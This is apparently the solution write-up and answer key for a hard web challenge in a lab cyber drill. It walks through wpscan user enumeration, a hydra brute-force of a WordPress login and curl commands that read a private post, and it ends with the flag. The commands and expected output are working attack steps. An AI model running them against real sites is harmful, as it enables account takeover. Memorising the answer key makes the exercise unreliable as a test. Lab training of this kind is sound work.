# Solution — 03-web / hard

**Given to you:** `problem/03-web/hard/` → `problem.md`, `passwords.txt`
**Target:** a real WordPress site running inside the lab at `http://wordpress`.

### Step 1 — Start and provision the WordPress target

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
./lab/lab.sh wp
```

**Expected output (tail)**
```
[*] done.
[*] target: http://wordpress  (host: http://127.0.0.1:8080)
```
This brings up `wordpress` + `wp-db` on `labnet` and seeds the content. It is
idempotent — if it's already provisioned it just reports the target.

### Step 2 — Open a shell inside the lab (the attack box)

**Command**
```bash
./lab/lab.sh shell
mkdir -p ~/workspace/web-hard && cd ~/workspace/web-hard
cp /root/workspace/../../problem/03-web/hard/passwords.txt . 2>/dev/null || \
  cat > passwords.txt   # or copy passwords.txt in from the host checkout
```
Simplest: copy `passwords.txt` into `lab/workspace/web-hard/` on the host first,
then `cd ~/workspace/web-hard` inside the box. From here, the target is
`http://wordpress`.

### Step 3 — Enumerate users with wpscan

**Command**
```bash
wpscan --url http://wordpress --no-banner --no-update -e u
```

**Expected output (trimmed)**
```
[i] User(s) Identified:
[+] admin
 | Found By: Author Posts - Author Pattern (Passive Detection)
[+] blogadmin
 | Found By: Wp Json Api (Aggressive Detection)
 |  - http://wordpress/wp-json/wp/v2/users/?per_page=100&page=1
[i] 2 user(s) Identified.
```
Two accounts. `admin` is the site owner; `blogadmin` is the editor we'll target.
The lab image ships wpscan's vulnerability database, so `--no-update` works
offline. If you ever see *"Scan Aborted: Update required"* (e.g. after a manual
DB purge), run `wpscan --update` once first — it needs internet.

### Step 4 — Brute-force the editor's password with hydra

WordPress's `wp-login.php` answers with the string *"is incorrect"* on a failed
login, so that's our hydra failure marker.

**Command**
```bash
hydra -l blogadmin -P passwords.txt wordpress http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&testcookie=1:F=is incorrect" \
  -t 4 -f
```

**Expected output**
```
[80][http-post-form] host: wordpress   login: blogadmin   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```
`-f` stops at the first hit; `F=is incorrect` is the failure string (hydra
reports the response that lacks it).

### Step 5 — Log in and read the private post

Authenticate against `wp-login.php`, keep the cookie jar, then list the private
posts from the admin screen and read the one that holds the flag.

**Command**
```bash
# log in, saving the auth cookies
curl -s -c cj.txt -b "wordpress_test_cookie=WP Cookie check" \
  --data-urlencode "log=blogadmin" --data-urlencode "pwd=sunshine" \
  --data-urlencode "wp-submit=Log In" --data-urlencode "redirect_to=http://wordpress/wp-admin/" \
  --data-urlencode "testcookie=1" http://wordpress/wp-login.php -o /dev/null

# find the private post's id, then read it and pull the flag
id=$(curl -s -b cj.txt "http://wordpress/wp-admin/edit.php?post_status=private" \
       | grep -oE "post=[0-9]+" | grep -oE "[0-9]+" | sort -u | head -1)
curl -s -b cj.txt "http://wordpress/wp-admin/post.php?post=$id&action=edit" \
  | grep -oE "NCD2026\{[^}]+\}" | head -1
```

**Expected output**
```
NCD2026{wp_us3r_enum_th3n_pwd_att4ck}
```

### Step 6 — Stop the target (optional)

```bash
./lab/lab.sh wp-stop
```

### Flag

```
NCD2026{wp_us3r_enum_th3n_pwd_att4ck}
```
